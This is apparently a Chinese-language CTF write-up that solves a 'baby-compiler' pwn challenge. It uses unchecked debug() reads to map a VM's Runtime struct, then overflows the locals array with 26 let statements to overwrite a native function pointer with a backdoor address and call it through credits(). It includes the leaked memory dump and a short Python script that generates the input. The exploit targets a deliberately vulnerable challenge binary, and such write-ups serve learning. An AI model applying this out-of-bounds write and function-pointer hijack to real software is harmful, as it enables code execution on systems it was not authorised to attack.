这次的复杂程度似乎明显增加了,题目给了一个mini编译器
题目除了给出elf文件外,还有一个c语言源文件,加上题目对这个mini编译器的一些说明
> 1. `let x = 数字;` | 声明一个变量，值只能是整数常量 | `let a = 123;` / `let b = 0x401000;`
> 2. `arr[下标] = 数字;` | 向数组写入一个值 | `arr[0] = 0x1337;`
> 3. `print(数字);` | 打印一个数字 | `print(42);`
> 4. `debug(数字);` | 查看 locals 某个 slot 的值 | `debug(0);`
> 5. ？？？？
> 
> 输入完毕后在最后一行发送 `EOF`结束，`EXIT`退出。程序会自动编译并执行。
> 
> `#` 开头为注释，可以用`./baby-compiler --help` 查看语法。

似乎没有什么头绪

# C语言源码
既然给了源代码,那当然很重要,先看看
里面给我们了这个编译器的基本逻辑,大体包含两个部分:**编译器**和**虚拟机**
编译器负责将输入code转成程序自己的机器码(也就是自己虚拟的"汇编指令"),vm虚拟机负责执行这些字节码,使用字节码+要操作数的方式
## 编译器
大部分都被隐蔽了,但题目给了我们一个关键的函数和注释
```c
static void compile_let(/* Compiler *c, char *line */) {
    /*
     * Allocates a new slot: c->local_count++
     * Slot number becomes the operand of OP_SET_LOCAL.
     * The compiler allows up to COMPILER_MAX_LOCALS variables.
     * How many is that?.
     */
    uint8_t slot = c->local_count++;
    emit_byte(OP_CONST_U64);  emit_qword(value);
    emit_byte(OP_SET_LOCAL);  emit_byte(slot);
}
```
这个函数负责声明并储存一个变量
这里声明了一个slot来储存变量的'下标'
`OP_CONST_U64`用来将后面的操作数写入"累加器(accumulator)" --也就是虚拟机的寄存器,然后`OP_SET_LOCAL`将刚刚累加器里面的值存进后面slot对应的变量

## VM
虚拟机的逻辑大概是:先声明一个累加器,然后进入无限循环,依次读取op操作数,然后执行对应的命令

## 声明的结构体
直接看作者加了注释的最重要的一个runtime 
```c
/*
 * Runtime struct — the sizes are REDACTED by [REDACTED].
 * Use `--dump-bytecode` and `debug(N)` to figure them out.
 */
typedef struct Runtime {
    Value   locals[???];
    ObjArray arr;
    Value   arr_items[???];
    NativeFn natives[???];
} Runtime;
```
虽然里面的东西的大小被隐藏了,但提示了可以用其他的方式来间接得到
那这个runtime储存了一些什么呢:
- locals: 根据上面`ompile_let`函数和vm的case`OP_SET_LOCAL`:
```c
case OP_SET_LOCAL: {
            uint8_t slot = /* read slot */;
            runtime->locals[slot] = accumulator;     // <-- NO BOUNDS CHECK
            break;
        }
```
这里将accumulater里面的值存进了local里面,而寄存器里边的值就是变量value的值,所以可以得到,local就是用于存储变量的数组,是有固定的大小的
- arr的类型是`ObjArray`
```c
typedef struct {
    size_t len;
    size_t cap;
    Value *items;
} ObjArray;
```
这里的cap是*capasity*(容量)的缩写,可以看出这个arr是用来储存数组的各种信息,包括长度,容量,还有对应元素的指针
- 最重要的`natives`
类型是`nativefn`推测是本地函数的意思,我们依然根据下面的vm来推测
```c
case OP_PRINT:
    runtime->natives[0](runtime, accumulator); // <-- indirect call间接调用
    break;
case OP_CREDITS:
    runtime->natives[1]( /* ... */ );
    break;
```
这里前者调用了0号,应该是print函数
后者调用了一号函数,经过运行,和ida查看,这个只是用来输出了一段中二文本

# pwn!
注意到这个是一个pwn题,而我们现在还没有开始分析他的栈?
对于这个vm来说,栈就是存储临时变量的地方--也就是:runtime

c语言里,结构体的在内存空间里面是连续的(在不考虑对齐的情况下),所以前面的数据如果在写入时没有限制就会溢出到后面的成员里面
对pwn拿shell来说,当然是后面的natives函数最有用啦,只要将后门函数放到naitve里面,用已知的`OP_PRINT`和`OP_CREDITS`都能调用函数执行拿shell

## 获取内存大小
直接运行程序,后面接`--dump-bytecode`命令可以获得程序的汇编码,
用debug可以查看locals对应的值----吗?
查看对应的源码可以发现这里并没有对输入的数字做限制,那同在一片内存中,**debug就能读取到后面的内容!**

每个slot大小是一个value,也就是两个`uint64_t`=16B
arr的大小也能算, = size_t\*2+\*value=32B(64位程序指针大小是8B)
我们先绘制一个大概的'栈'图

| 类型         | 大小    |
| ---------- | ----- |
| loclas\[?] | 16\*X |
| arr        | 8+8+8 |
| arr_items  | 16\*Y |
| nativeFN   |       |
只需要获得XY的大小,就能精确溢出到native,因为let也没有限制,可以一直往下写

直接用很多的debug来读取后面的内存,如果读到了长得像地址的玩意儿就是到了arr.items,就能确定locals的大小,同理也能确定arritem的大小

这次都无需使用pwntool,生成到99的debug,直接输入程序先试试
```
[debug] locals[0] = 88
[debug] locals[1] = 99
[debug] locals[2] = 0
[debug] locals[3] = 0
[debug] locals[4] = 0
[debug] locals[5] = 0
[debug] locals[6] = 0
[debug] locals[7] = 0
[debug] locals[8] = 0
[debug] locals[9] = 0
[debug] locals[10] = 0
[debug] locals[11] = 0
[debug] locals[12] = 0
[debug] locals[13] = 0
[debug] locals[14] = 0
[debug] locals[15] = 0
[debug] locals[16] = 8  <-- this overlaps arr fields!
[debug] locals[17] = 198964152  <-- this overlaps arr fields!
[debug] locals[18] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[19] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[20] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[21] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[22] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[23] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[24] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[25] = 0  <-- this overlaps arr_items / natives area!
[debug] locals[26] = 4202518  <-- way out of bounds...
[debug] locals[27] = 4202483  <-- way out of bounds...
[debug] locals[28] = 13555223698236772  <-- way out of bounds...
[debug] locals[29] = 2911424749586612224  <-- way out of 
```
(这个题怪好心的,还加了注释)
很明显了,前面的两个变量是我自己声明的,到locals\[16]的时候出现了一个8,明显是到了`arr.len`,所以locals的长度X=16
到locals\[26]又变成地址,那中间的就是数组元素了,大小Y=8

这个栈就可以明确了

| 类型        | 大小     |
| --------- | ------ |
| loclas    | 16\*16 |
| arr       | 24     |
| arr_items | 16\*8  |
| nativeFN  |        |

一个let声明变量就是一个value = 16B
需要let 16+2+8=26个变量,下面的就是函数了
但是要注意的是,因为arr是24B,所以let到下面的items的时候会发生错位,也就是第27个solt前8B在items,后8B在native\[0]
根据value的定义,后8B保存的是type类型,所以写不进去,只能向后再写16B,覆写native\[1],再调用那个看起来没什么用的credits函数来调用native\[1]即可

也就是26个let+后门函数+credits()
```python
for i in range(26):
    print("let " +str(i) +'='+ str(i))
print('let backdoor = 0x402079')
print('credits()')
```
(脚本最简单的一集)
运行后直接可以后门会直接输出flag
(✪ω✪)